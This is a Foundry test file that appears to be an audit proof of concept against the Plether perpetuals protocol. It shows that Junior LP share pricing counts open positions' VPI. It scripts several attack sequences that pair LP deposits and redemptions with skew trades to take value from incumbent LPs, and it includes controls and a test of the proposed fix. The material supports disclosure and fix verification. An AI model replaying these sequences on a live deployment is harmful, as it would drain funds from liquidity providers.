// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;

import {HousePoolAsyncTestBase} from "target/perps/test/perps/shared/HousePoolTestBase.sol";
import {CfdEngine} from "@plether/perps/CfdEngine.sol";
import {CfdTypes} from "@plether/perps/CfdTypes.sol";
import {OrderV3Types} from "@plether/perps/OrderV3Types.sol";
import {TrancheVault} from "@plether/perps/TrancheVault.sol";
import {HousePoolEngineViewTypes} from "@plether/perps/interfaces/HousePoolEngineViewTypes.sol";
import {ICfdEngineTypes} from "@plether/perps/interfaces/ICfdEngineTypes.sol";
import {IHousePool} from "@plether/perps/interfaces/IHousePool.sol";
import {IOrderRouterAdminHost} from "@plether/perps/interfaces/IOrderRouterAdminHost.sol";
import {OracleFreshnessPolicyLib} from "@plether/perps/libraries/OracleFreshnessPolicyLib.sol";
import {SolvencyAccountingLib} from "@plether/perps/libraries/SolvencyAccountingLib.sol";
import {MockPyth} from "@plether/test-utils/MockPyth.sol";
import {console2} from "forge-std/console2.sol";

/// The production CfdEngineProtocolLens HousePool views (src/CfdEngineProtocolLens.sol:59-101) with the recommended
/// fix: the terminal LP price delta subtracts the open positions' signed lifetime VPI. Three fixed accounts stand in for
/// the on-chain aggregate the fix would maintain. Used only by test_junior_nav_ignores_open_vpi_accrued_negative_vpiNeutralNavRemovesTheGain.
contract VpiNeutralProtocolLens {

    CfdEngine public immutable engineContract;
    address public immutable account0;
    address public immutable account1;
    address public immutable account2;

    constructor(
        address engine_,
        address account0_,
        address account1_,
        address account2_
    ) {
        engineContract = CfdEngine(engine_);
        account0 = account0_;
        account1 = account1_;
        account2 = account2_;
    }

    function getHousePoolInputSnapshot(
        uint256 markStalenessLimit
    ) external view returns (HousePoolEngineViewTypes.HousePoolInputSnapshot memory snapshot) {
        ICfdEngineTypes.TerminalNavSnapshot memory terminalSnapshot = engineContract.terminalNavSnapshot();
        uint256 poolAssets = engineContract.pool().totalAssets();
        snapshot.physicalAssets = poolAssets;
        snapshot.netPhysicalAssets = poolAssets;
        snapshot.maxLiabilityAssets = terminalSnapshot.maxDirectionalLiabilityAssets;
        snapshot.supplementalReservedAssets = SolvencyAccountingLib.settlementBufferTargetAssets(
            snapshot.maxLiabilityAssets, engineContract.settlementBufferBps()
        );
        (,,,,,, int256 vpi0) = engineContract.positions(account0);
        (,,,,,, int256 vpi1) = engineContract.positions(account1);
        (,,,,,, int256 vpi2) = engineContract.positions(account2);
        snapshot.terminalLpPriceDeltaAssets = terminalSnapshot.terminalLpPriceDeltaAssets - vpi0 - vpi1 - vpi2; // the fix
        snapshot.terminalNavBookVersion = terminalSnapshot.bookVersion;
        snapshot.traderClaimBalanceAssets = terminalSnapshot.totalTraderClaimsAssets;
        snapshot.hasOpenPositions = terminalSnapshot.hasOpenPositions;
        snapshot.markFreshnessRequired = terminalSnapshot.hasOpenPositions;
        if (snapshot.markFreshnessRequired) {
            snapshot.maxMarkStaleness = OracleFreshnessPolicyLib.getPolicy(
                    OracleFreshnessPolicyLib.Mode.PoolReconcile,
                    engineContract.isOracleFrozen(),
                    engineContract.isFadWindow(),
                    engineContract.engineMarkStalenessLimit(),
                    markStalenessLimit,
                    0,
                    0,
                    engineContract.fadMaxStaleness()
                )
            .maxStaleness;
        }
    }

    function getHousePoolStatusSnapshot()
        external
        view
        returns (HousePoolEngineViewTypes.HousePoolStatusSnapshot memory snapshot)
    {
        snapshot.lastMarkTime = engineContract.lastMarkTime();
        snapshot.oracleFrozen = engineContract.isOracleFrozen();
        snapshot.degradedMode = engineContract.degradedMode();
    }

}

/// Junior LP entry and exit are priced from a NAV that already contains the open positions' signed lifetime VPI.
/// The lifetime clamp gives that VPI back when skew reverts, so an LP who enters while it is low and exits while it
/// is high takes the difference from the Junior LPs who stay.
///
/// Every economic action goes through a public entrypoint: OrderRouter.commitOrder, a keeper's
/// OrderRouter.executeOrder with a Pyth update published after the commit, TrancheVault request/claim, and
/// OrderRouter.settleLpEpoch. Release parameters follow the v2.0.0 Arbitrum Sepolia manifest. The pool starts as the
/// deployment stood at block 324,707,355: about 1M Junior, 1M Senior, no open positions.
contract PocTest is HousePoolAsyncTestBase {

    address internal attacker = makeAddr("attacker"); // one address: Junior LP and trader
    address internal victim = makeAddr("victim"); // incumbent Junior LP
    address internal seniorLp = makeAddr("seniorLp");
    address internal trader = makeAddr("trader"); // ordinary trader holding skew
    address internal depositor = makeAddr("depositor"); // ordinary Junior depositor
    address internal hedge = makeAddr("hedge"); // the attacker's second trading account (one position per account)
    address internal keeper = makeAddr("keeper");
    uint256 internal clientNonce;
    uint64 internal constant TICK_CONF = 10_000; // 1 bp of a 1e8 price

    function _riskParams() internal pure override returns (CfdTypes.RiskParams memory) {
        return CfdTypes.RiskParams({
            vpiFactor: 1e16,
            maxSkewRatio: 0.4e18,
            maintMarginBps: 10,
            initMarginBps: 20,
            fadMarginBps: 300,
            baseCarryBps: 500,
            minBountyAssets: 1e6,
            bountyBps: 10,
            keeperShareBps: 5000,
            protocolShareBps: 0
        });
    }

    function _initialJuniorDeposit() internal pure override returns (uint256) {
        return 0;
    }

    function _initialSeniorDeposit() internal pure override returns (uint256) {
        return 0;
    }

    function _initialJuniorSeedDeposit() internal pure override returns (uint256) {
        return 1e6;
    }

    function _initialSeniorSeedDeposit() internal pure override returns (uint256) {
        return 1e6;
    }

    function setUp() public override {
        super.setUp();
        // Release values through the owner timelocks.
        IHousePool.PoolConfig memory pc = _currentPoolConfig();
        pc.maxSeniorExposureAssets = 40_000_000e6;
        pc.maxSeniorShareBps = 8000;
        pool.proposePoolConfig(pc);
        IOrderRouterAdminHost.RouterConfig memory rc = _routerConfig();
        rc.minOpenNotionalAssets = 1000e6;
        rc.adverseConfidenceMultiplierBps = 2500;
        routerAdmin.proposeRouterConfig(rc);
        vm.warp(vm.getBlockTimestamp() + 72 hours + 1);
        pool.finalizePoolConfig();
        routerAdmin.finalizeRouterConfig();
        vm.warp(SETUP_TIMESTAMP + 7 days); // a weekday, away from FAD and frozen windows
        vm.roll(vm.getBlockNumber() + 1);
        baseMockPyth.setSynchronizeLegacyUniquePrices(false);
        assertEq(engine.executionFeeBps(), 4);
        assertEq(engine.settlementBufferBps(), 25);
        _refreshMark();
        _lpEnter(juniorVault, victim, 1_000_000e6);
        _lpEnter(seniorVault, seniorLp, 1_000_000e6);
    }

    // ------------------------------------------------------------------------------------------------ tests

    /// Exit premium: the attacker's own skew-increasing open prepays VPI, which is booked as Junior NAV at once.
    /// The attacker redeems while the position is open, then closes it and the lifetime clamp refunds the VPI.
    function test_junior_nav_ignores_open_vpi_accrued_attack_prepaidVpiExitPremium() public {
        uint256 snap = vm.snapshotState();
        (int256 controlAttacker, int256 controlVictim) = _exitPremium(false, 1);
        vm.revertToState(snap);
        uint256 t0 = vm.getBlockTimestamp();
        (int256 attack, int256 victimDelta) = _exitPremium(true, 1);
        console2.log("seconds elapsed", vm.getBlockTimestamp() - t0);
        _report("exit premium, one cycle", attack, victimDelta, controlAttacker, controlVictim);
        assertGt(attack - controlAttacker, 0, "attacker profits");
        assertLt(victimDelta - controlVictim, 0, "incumbent Junior LP loses");
    }

    /// Entry discount: an ordinary trader holds long skew. Two minutes before an LP epoch boundary the attacker opens
    /// a short that removes it and is paid the VPI rebate from pool cash, so its pending Junior deposit activates at a
    /// NAV lowered by the rebate. The attacker closes the short (the rebate is clawed back) and redeems.
    function test_junior_nav_ignores_open_vpi_accrued_attack_rebateEntryDiscountAgainstOrdinarySkew() public {
        _openOrdinarySkew(800_000e18); // 40% of depth, the skew cap
        uint256 snap = vm.snapshotState();
        (int256 controlAttacker, int256 controlVictim) = _entryDiscount(false);
        vm.revertToState(snap);
        uint256 t0 = vm.getBlockTimestamp();
        (int256 attack, int256 victimDelta) = _entryDiscount(true);
        console2.log("seconds elapsed", vm.getBlockTimestamp() - t0);
        _report("entry discount against ordinary skew", attack, victimDelta, controlAttacker, controlVictim);
        assertGt(attack - controlAttacker, 0, "attacker profits");
        assertLt(victimDelta - controlVictim, 0, "incumbent Junior LP loses");
    }

    /// The gain does not need depth to fall before the close. An ordinary depositor's 1.4M entry settles in the same
    /// epoch as the attacker's redemption, so the close runs at the depth the position opened at and the curve itself
    /// refunds the prepaid VPI. The depositor entered at the raised NAV and carries part of that refund.
    function test_junior_nav_ignores_open_vpi_accrued_attack_exitPremiumAtUnchangedDepth() public {
        uint256 snap = vm.snapshotState();
        (int256 controlAttacker, int256 controlVictim, int256 controlDepositor) = _exitPremiumWithDepositor(false);
        vm.revertToState(snap);
        uint256 t0 = vm.getBlockTimestamp();
        (int256 attack, int256 victimDelta, int256 depositorDelta) = _exitPremiumWithDepositor(true);
        console2.log("seconds elapsed", vm.getBlockTimestamp() - t0);
        _report("exit premium at unchanged depth", attack, victimDelta, controlAttacker, controlVictim);
        console2.log("ordinary depositor: control, attack, attack minus control");
        console2.logInt(controlDepositor);
        console2.logInt(depositorDelta);
        console2.logInt(depositorDelta - controlDepositor);
        assertGt(attack - controlAttacker, 0, "attacker profits without any depth drop");
        assertLt(depositorDelta - controlDepositor, 0, "the depositor who entered at the raised NAV loses");
    }

    /// Depth-amplified rebate. VPI is priced at trade-time depth. The attacker's 3M deposit raises depth, so its long
    /// reaches 1.9M; its own exit then shrinks depth back to about 2M while the long stays open. In each later window
    /// the attacker's second account opens the skew-reducing short and is paid k/2 * S^2 / D (k the VPI factor, S the
    /// size, D the depth) at the small depth, about 2.5 times the long's charge; the attacker's deposit activates at
    /// the NAV that rebate lowered; the lifetime clamp makes the short repay all of it; the attacker exits. From the
    /// curve, every leg nets zero lifetime VPI.
    function test_junior_nav_ignores_open_vpi_accrued_attack_depthAmplifiedRebate() public {
        uint256 snap = vm.snapshotState();
        (int256 controlAttacker, int256 controlVictim) = _depthAmplified(false, 3, 1_900_000e18);
        vm.revertToState(snap);
        uint256 t0 = vm.getBlockTimestamp();
        (int256 attack, int256 victimDelta) = _depthAmplified(true, 3, 1_900_000e18);
        console2.log("seconds elapsed", vm.getBlockTimestamp() - t0);
        _report("depth-amplified rebate, three windows", attack, victimDelta, controlAttacker, controlVictim);
        assertGt(attack - controlAttacker, 0, "attacker profits");
        assertLt(victimDelta - controlVictim, 0, "incumbent Junior LP loses");
    }

    /// The same sequence for five windows at 1,965,300: in my bisection in 100-token lots (a separate run), the largest
    /// size whose opens (the long in window 1, a rebate short in each of windows 2-5) pass the open's settlement-buffer
    /// check (CfdEnginePlanLib.sol:421-424). One lot more is refused at commit in window 5 with
    /// OrderRouter__PredictableOpenInvalid(7), SOLVENCY_EXCEEDED.
    function test_junior_nav_ignores_open_vpi_accrued_attack_depthAmplifiedRebateAtBound() public {
        uint256 snap = vm.snapshotState();
        (int256 controlAttacker, int256 controlVictim) = _depthAmplified(false, 5, 1_965_300e18);
        vm.revertToState(snap);
        uint256 t0 = vm.getBlockTimestamp();
        (int256 attack, int256 victimDelta) = _depthAmplified(true, 5, 1_965_300e18);
        console2.log("seconds elapsed", vm.getBlockTimestamp() - t0);
        _report(
            "depth-amplified rebate at the bound, five windows", attack, victimDelta, controlAttacker, controlVictim
        );
        assertGt(attack - controlAttacker, 0, "attacker profits");
        assertLt(victimDelta - controlVictim, 0, "incumbent Junior LP loses");
    }

    /// The exit premium repeats: four cycles back to back.
    function test_junior_nav_ignores_open_vpi_accrued_attack_repeatedCycles() public {
        uint256 snap = vm.snapshotState();
        (int256 controlAttacker, int256 controlVictim) = _exitPremium(false, 4);
        vm.revertToState(snap);
        uint256 t0 = vm.getBlockTimestamp();
        (int256 attack, int256 victimDelta) = _exitPremium(true, 4);
        console2.log("seconds elapsed", vm.getBlockTimestamp() - t0);
        _report("exit premium, four cycles", attack, victimDelta, controlAttacker, controlVictim);
        assertGt(attack - controlAttacker, 0, "profit accumulates");
        assertLt(victimDelta - controlVictim, 0, "loss accumulates");
    }

    /// An open and close at the skew cap without the LP leg loses fees, spread and carry: the profit comes from LP
    /// pricing.
    function test_junior_nav_ignores_open_vpi_accrued_negative_tradingLegAloneLoses() public {
        _fundTrader(attacker, 150_000e6);
        uint256 start = clearinghouse.balanceAssets(attacker);
        _refreshMark();
        _trade(attacker, CfdTypes.Side.LONG, 800_000e18, 100_000e6, false);
        _step(2 hours);
        _refreshMark();
        _trade(attacker, CfdTypes.Side.LONG, 800_000e18, 0, true);
        int256 net = int256(clearinghouse.balanceAssets(attacker)) - int256(start);
        console2.log("trading leg alone, attacker net (USDG atoms)");
        console2.logInt(net);
        assertLt(net, 0, "VPI round trip alone is not profitable");
    }

    /// With an equivalent of the recommended NAV term in place, the attacker ends below its starting funds in all
    /// three forms rerun.
    function test_junior_nav_ignores_open_vpi_accrued_negative_vpiNeutralNavRemovesTheGain() public {
        VpiNeutralProtocolLens fixedLens = new VpiNeutralProtocolLens(address(engine), attacker, trader, hedge);
        vm.etch(address(pool.ENGINE_PROTOCOL_LENS()), address(fixedLens).code);
        uint256 snap = vm.snapshotState();
        (int256 exitAttack, int256 exitVictim) = _exitPremium(true, 1);
        vm.revertToState(snap);
        _openOrdinarySkew(800_000e18);
        (int256 entryAttack, int256 entryVictim) = _entryDiscount(true);
        vm.revertToState(snap);
        (int256 amplifiedAttack,) = _depthAmplified(true, 3, 1_900_000e18);
        console2.log("with the fix: exit premium attacker, incumbent; entry discount attacker, incumbent");
        console2.logInt(exitAttack);
        console2.logInt(exitVictim);
        console2.logInt(entryAttack);
        console2.logInt(entryVictim);
        console2.log("with the fix: depth-amplified rebate, attacker");
        console2.logInt(amplifiedAttack);
        assertLt(exitAttack, 0, "exit premium removed");
        assertLt(entryAttack, 0, "entry discount removed");
        assertLt(amplifiedAttack, 0, "depth-amplified rebate removed");
    }

    /// Without any trade, the attacker's deposit and redemption gain nothing.
    function test_junior_nav_ignores_open_vpi_accrued_control_lpRoundTripOnly() public {
        (int256 attack, int256 victimDelta) = _exitPremium(false, 1);
        console2.log("LP round trip only: attacker, incumbent (USDG atoms)");
        console2.logInt(attack);
        console2.logInt(victimDelta);
        assertLe(attack, 0, "no free value without the VPI leg");
    }

    // ------------------------------------------------------------------------------------------------ scenarios

    function _exitPremium(
        bool withVpiLeg,
        uint256 cycles
    ) internal returns (int256 attackerNet, int256 victimDelta) {
        uint256 victimStart = _juniorValueOf(victim);
        uint256 treasuryStart = clearinghouse.balanceAssets(engine.protocolTreasury());
        uint256 keeperStart = clearinghouse.balanceAssets(keeper) + settlementToken.balanceOf(keeper);
        settlementToken.mint(attacker, 1_400_000e6);
        _fundTrader(attacker, 150_000e6);
        uint256 walletStart = settlementToken.balanceOf(attacker);
        uint256 marginStart = clearinghouse.balanceAssets(attacker);
        for (uint256 i; i < cycles; ++i) {
            uint256 shares = _lpEnter(juniorVault, attacker, settlementToken.balanceOf(attacker));
            if (withVpiLeg) {
                _refreshMark();
                _trade(attacker, CfdTypes.Side.LONG, 1_200_000e18, 100_000e6, false);
                if (i == 0) {
                    console2.log("long's vpiAccrued after its open (USDG atoms; positive = charge)");
                    console2.logInt(_vpiAccrued(attacker));
                }
            }
            _redeemAfterCooldown(shares);
            if (withVpiLeg) {
                uint256 beforeClose = clearinghouse.balanceAssets(attacker);
                _refreshMark();
                _trade(attacker, CfdTypes.Side.LONG, 1_200_000e18, 0, true);
                if (i == 0) {
                    console2.log("close: change in the attacker's clearinghouse balance (USDG atoms)",
                        clearinghouse.balanceAssets(attacker) - beforeClose);
                }
            }
        }
        attackerNet = int256(settlementToken.balanceOf(attacker)) - int256(walletStart)
            + int256(clearinghouse.balanceAssets(attacker)) - int256(marginStart);
        victimDelta = int256(_juniorValueOf(victim)) - int256(victimStart);
        console2.log("treasury and keeper gains (USDG atoms)");
        console2.logInt(int256(clearinghouse.balanceAssets(engine.protocolTreasury())) - int256(treasuryStart));
        console2.logInt(int256(clearinghouse.balanceAssets(keeper) + settlementToken.balanceOf(keeper))
            - int256(keeperStart));
    }

    function _depthAmplified(
        bool withLegs,
        uint256 windows,
        uint256 size
    ) internal returns (int256 attackerNet, int256 victimDelta) {
        uint256 victimStart = _juniorValueOf(victim);
        settlementToken.mint(attacker, 3_000_000e6);
        _fundTrader(attacker, 200_000e6);
        _fundTrader(hedge, 200_000e6);
        uint256 walletStart = settlementToken.balanceOf(attacker);
        uint256 marginStart = clearinghouse.balanceAssets(attacker) + clearinghouse.balanceAssets(hedge);
        for (uint256 w; w < windows; ++w) {
            if (withLegs && w > 0) {
                _refreshMark();
                console2.log("depth before the hedge's rebate open (USDG atoms)", pool.totalAssets());
                _trade(hedge, CfdTypes.Side.SHORT, size, 50_000e6, false);
                if (w == 1) {
                    console2.log("hedge's vpiAccrued after its first rebate open (USDG atoms; negative = rebate)");
                    console2.logInt(_vpiAccrued(hedge));
                }
            }
            uint256 shares = _lpEnter(juniorVault, attacker, settlementToken.balanceOf(attacker));
            if (withLegs) {
                _refreshMark();
                if (w == 0) {
                    _trade(attacker, CfdTypes.Side.LONG, size, 100_000e6, false);
                    console2.log("long's vpiAccrued after its open (USDG atoms; positive = charge)");
                    console2.logInt(_vpiAccrued(attacker));
                } else {
                    _trade(hedge, CfdTypes.Side.SHORT, size, 0, true);
                }
            }
            _redeemAfterCooldown(shares);
        }
        if (withLegs) {
            _refreshMark();
            _trade(attacker, CfdTypes.Side.LONG, size, 0, true);
        }
        attackerNet = int256(settlementToken.balanceOf(attacker)) - int256(walletStart)
            + int256(clearinghouse.balanceAssets(attacker) + clearinghouse.balanceAssets(hedge)) - int256(marginStart);
        victimDelta = int256(_juniorValueOf(victim)) - int256(victimStart);
    }

    function _exitPremiumWithDepositor(
        bool withVpiLeg
    ) internal returns (int256 attackerNet, int256 victimDelta, int256 depositorDelta) {
        uint256 victimStart = _juniorValueOf(victim);
        settlementToken.mint(attacker, 1_400_000e6);
        _fundTrader(attacker, 150_000e6);
        uint256 walletStart = settlementToken.balanceOf(attacker);
        uint256 marginStart = clearinghouse.balanceAssets(attacker);
        uint256 shares = _lpEnter(juniorVault, attacker, 1_400_000e6);
        uint256 depthAtOpen = pool.totalAssets();
        if (withVpiLeg) {
            _refreshMark();
            _trade(attacker, CfdTypes.Side.LONG, 1_200_000e18, 100_000e6, false);
        }
        uint256 unlock = juniorVault.lastDepositTime(attacker) + juniorVault.DEPOSIT_COOLDOWN();
        vm.warp(unlock);
        vm.roll(vm.getBlockNumber() + 1);
        _refreshMark();
        uint256 redeemId = _lpRequestRedeem(juniorVault, attacker, shares);
        uint256 depositId = _lpRequestDeposit(juniorVault, depositor, 1_400_000e6);
        assertEq(pool.lpEpochStart(depositId), pool.lpEpochStart(redeemId), "same settlement epoch");
        vm.warp(pool.lpEpochStart(redeemId) - 60);
        vm.roll(vm.getBlockNumber() + 1);
        _refreshMark();
        _routerSettleAt(redeemId, 5);
        _lpClaimRedeem(juniorVault, redeemId, attacker);
        uint256 depositorShares = _lpClaimDeposit(juniorVault, depositId, depositor);
        console2.log("pool depth at the open and at the close (USDG atoms)", depthAtOpen, pool.totalAssets());
        if (withVpiLeg) {
            _refreshMark();
            _trade(attacker, CfdTypes.Side.LONG, 1_200_000e18, 0, true);
        }
        attackerNet = int256(settlementToken.balanceOf(attacker)) - int256(walletStart)
            + int256(clearinghouse.balanceAssets(attacker)) - int256(marginStart);
        victimDelta = int256(_juniorValueOf(victim)) - int256(victimStart);
        depositorDelta = int256(_juniorValueOf(depositor)) - int256(1_400_000e6);
        depositorShares;
    }

    function _entryDiscount(
        bool withRebateLeg
    ) internal returns (int256 attackerNet, int256 victimDelta) {
        uint256 victimStart = _juniorValueOf(victim);
        settlementToken.mint(attacker, 3_000_000e6);
        _fundTrader(attacker, 150_000e6);
        uint256 walletStart = settlementToken.balanceOf(attacker);
        uint256 marginStart = clearinghouse.balanceAssets(attacker);

        _refreshMark();
        uint256 depositId = _lpRequestDeposit(juniorVault, attacker, 3_000_000e6);
        uint256 boundary = pool.lpEpochStart(depositId);
        vm.warp(boundary - 120);
        vm.roll(vm.getBlockNumber() + 1);
        if (withRebateLeg) {
            _refreshMark();
            _trade(attacker, CfdTypes.Side.SHORT, 800_000e18, 10_000e6, false);
            console2.log("short's vpiAccrued after its rebate open (USDG atoms; negative = rebate)");
            console2.logInt(_vpiAccrued(attacker));
        }
        _refreshMark();
        console2.log(
            "Junior NAV per share about two minutes before activation (1e24 = 1 USDG per share)",
            _juniorNavPerShareRay()
        );
        _routerSettleAt(depositId, 5);
        uint256 shares = _lpClaimDeposit(juniorVault, depositId, attacker);
        if (withRebateLeg) {
            _refreshMark();
            _trade(attacker, CfdTypes.Side.SHORT, 800_000e18, 0, true);
        }
        _redeemAfterCooldown(shares);
        attackerNet = int256(settlementToken.balanceOf(attacker)) - int256(walletStart)
            + int256(clearinghouse.balanceAssets(attacker)) - int256(marginStart);
        victimDelta = int256(_juniorValueOf(victim)) - int256(victimStart);
    }

    function _openOrdinarySkew(
        uint256 size
    ) internal {
        _fundTrader(trader, 150_000e6);
        _refreshMark();
        _trade(trader, CfdTypes.Side.LONG, size, 100_000e6, false);
    }

    /// Redeem every share through the first epoch after the deposit cooldown.
    function _redeemAfterCooldown(
        uint256 shares
    ) internal {
        uint256 unlock = juniorVault.lastDepositTime(attacker) + juniorVault.DEPOSIT_COOLDOWN();
        if (vm.getBlockTimestamp() < unlock) {
            vm.warp(unlock);
            vm.roll(vm.getBlockNumber() + 1);
        }
        _refreshMark();
        uint256 redeemId = _lpRequestRedeem(juniorVault, attacker, shares);
        vm.warp(pool.lpEpochStart(redeemId) - 60);
        vm.roll(vm.getBlockNumber() + 1);
        _refreshMark();
        console2.log(
            "Junior NAV per share about a minute before redemption settles (1e24 = 1 USDG per share)",
            _juniorNavPerShareRay()
        );
        _routerSettleAt(redeemId, 5);
        _lpClaimRedeem(juniorVault, redeemId, attacker);
        assertEq(juniorVault.balanceOf(attacker), 0, "fully redeemed");
    }

    function _report(
        string memory tag,
        int256 attack,
        int256 victimDelta,
        int256 controlAttacker,
        int256 controlVictim
    ) internal pure {
        console2.log("==== %s (USDG atoms, 6 decimals) ====", tag);
        console2.log("control: attacker, incumbent Junior LP");
        console2.logInt(controlAttacker);
        console2.logInt(controlVictim);
        console2.log("attack: attacker, incumbent Junior LP");
        console2.logInt(attack);
        console2.logInt(victimDelta);
        console2.log("attack minus control: attacker, incumbent Junior LP");
        console2.logInt(attack - controlAttacker);
        console2.logInt(victimDelta - controlVictim);
    }

    // ------------------------------------------------------------------------------------------------ helpers

    function _ticks(
        uint256 publishTime,
        uint256 prevPublishTime
    ) internal pure returns (bytes[] memory data) {
        bytes32[] memory ids = _basePythFeedIds();
        MockPyth.FeedUpdate[] memory updates = new MockPyth.FeedUpdate[](ids.length);
        for (uint256 i; i < ids.length; ++i) {
            updates[i] =
                MockPyth.FeedUpdate(ids[i], MockPyth.MockPrice(1e8, TICK_CONF, -8, publishTime, prevPublishTime));
        }
        data = new bytes[](1);
        data[0] = abi.encode(updates);
    }

    function _step(
        uint256 secondsForward
    ) internal {
        vm.warp(vm.getBlockTimestamp() + secondsForward);
        vm.roll(vm.getBlockNumber() + 1);
    }

    function _refreshMark() internal {
        _step(2);
        bytes[] memory data = _ticks(vm.getBlockTimestamp() - 1, vm.getBlockTimestamp() - 2);
        vm.prank(keeper);
        router.updateMarkPrice(data);
    }

    /// Public V3 commit, then a separate keeper executes it with an update published after the commit.
    function _trade(
        address account,
        CfdTypes.Side side,
        uint256 size,
        uint256 margin,
        bool isClose
    ) internal {
        OrderV3Types.OrderRequest memory req = OrderV3Types.OrderRequest({
            clientOrderId: keccak256(abi.encode(account, ++clientNonce)),
            side: side,
            sizeDelta: size,
            marginDelta: margin,
            targetPrice: (side == CfdTypes.Side.LONG) == isClose ? type(uint256).max : 1,
            isClose: isClose,
            bounds: OrderV3Types.ExecutionBounds({
                submitBy: uint64(vm.getBlockTimestamp()) + 30,
                executionWindowSeconds: uint32(router.maxExecutionWindowSeconds()),
                allowedExecutionModes: 7,
                expectedConfigHash: router.lifecycleBook().currentExecutionConfigHash(),
                maxExecutionBountyAssets: type(uint256).max,
                maxExecutionNotionalAssets: type(uint256).max,
                maxGrossAccountDebitAssets: type(uint256).max,
                maxActionChargeAssets: type(uint256).max,
                maxExplicitFeesAssets: type(uint256).max,
                maxPostPositionSize: type(uint256).max,
                minPostSettlementBalanceAssets: 0,
                minPostPositionEquityAssets: 0,
                maxPostLeverageBps: type(uint32).max
            })
        });
        vm.prank(account);
        uint64 id = router.commitOrder(req);
        uint64 commitTime = router.lifecycleBook().pendingIntent(id).timing.commitTimestamp;
        _step(5);
        bytes[] memory data = _ticks(commitTime + 3, commitTime);
        vm.prank(keeper);
        OrderV3Types.ExecutionResult memory r = router.executeOrder(id, data);
        require(r.status == OrderV3Types.LifecycleStatus.Executed, "order not executed");
    }

    function _lpRequestDeposit(
        TrancheVault vault,
        address lp,
        uint256 assets
    ) internal returns (uint256 id) {
        if (settlementToken.balanceOf(lp) < assets) {
            settlementToken.mint(lp, assets - settlementToken.balanceOf(lp));
        }
        vm.startPrank(lp);
        settlementToken.approve(address(vault), assets);
        id = vault.requestDeposit(assets, lp, lp);
        vm.stopPrank();
    }

    function _lpClaimDeposit(
        TrancheVault vault,
        uint256 id,
        address lp
    ) internal returns (uint256 shares) {
        uint256 a = vault.claimableDepositRequest(id, lp);
        vm.prank(lp);
        shares = vault.claimDeposit(id, a, lp, lp);
    }

    function _lpRequestRedeem(
        TrancheVault vault,
        address lp,
        uint256 shares
    ) internal returns (uint256 id) {
        vm.prank(lp);
        id = vault.requestRedeem(shares, lp, lp);
    }

    function _lpClaimRedeem(
        TrancheVault vault,
        uint256 id,
        address lp
    ) internal returns (uint256 assets) {
        uint256 s = vault.claimableRedeemRequest(id, lp);
        vm.prank(lp);
        assets = vault.claimRedeem(id, s, lp, lp);
    }

    /// Permissionless Router settlement with an update published after the epoch boundary.
    function _routerSettleAt(
        uint256 epochId,
        uint256 secondsAfterBoundary
    ) internal {
        uint256 settleTime = pool.lpEpochStart(epochId) + secondsAfterBoundary;
        vm.warp(settleTime);
        vm.roll(vm.getBlockNumber() + 1);
        bytes[] memory data = _ticks(settleTime - 1, settleTime - 2);
        vm.prank(keeper);
        router.settleLpEpoch(data);
    }

    function _lpEnter(
        TrancheVault vault,
        address lp,
        uint256 assets
    ) internal returns (uint256 shares) {
        _refreshMark();
        uint256 id = _lpRequestDeposit(vault, lp, assets);
        _routerSettleAt(id, 5);
        shares = _lpClaimDeposit(vault, id, lp);
    }

    function _juniorNavPerShareRay() internal view returns (uint256) {
        (, uint256 j,,) = pool.getPendingTrancheState();
        return (j * 1e27) / juniorVault.accruedTotalSupply();
    }

    function _juniorValueOf(
        address lp
    ) internal view returns (uint256) {
        (, uint256 j,,) = pool.getPendingTrancheState();
        return (juniorVault.balanceOf(lp) * j) / juniorVault.accruedTotalSupply();
    }

    function _vpiAccrued(
        address account
    ) internal view returns (int256 acc) {
        (,,,,,, acc) = engine.positions(account);
    }

}
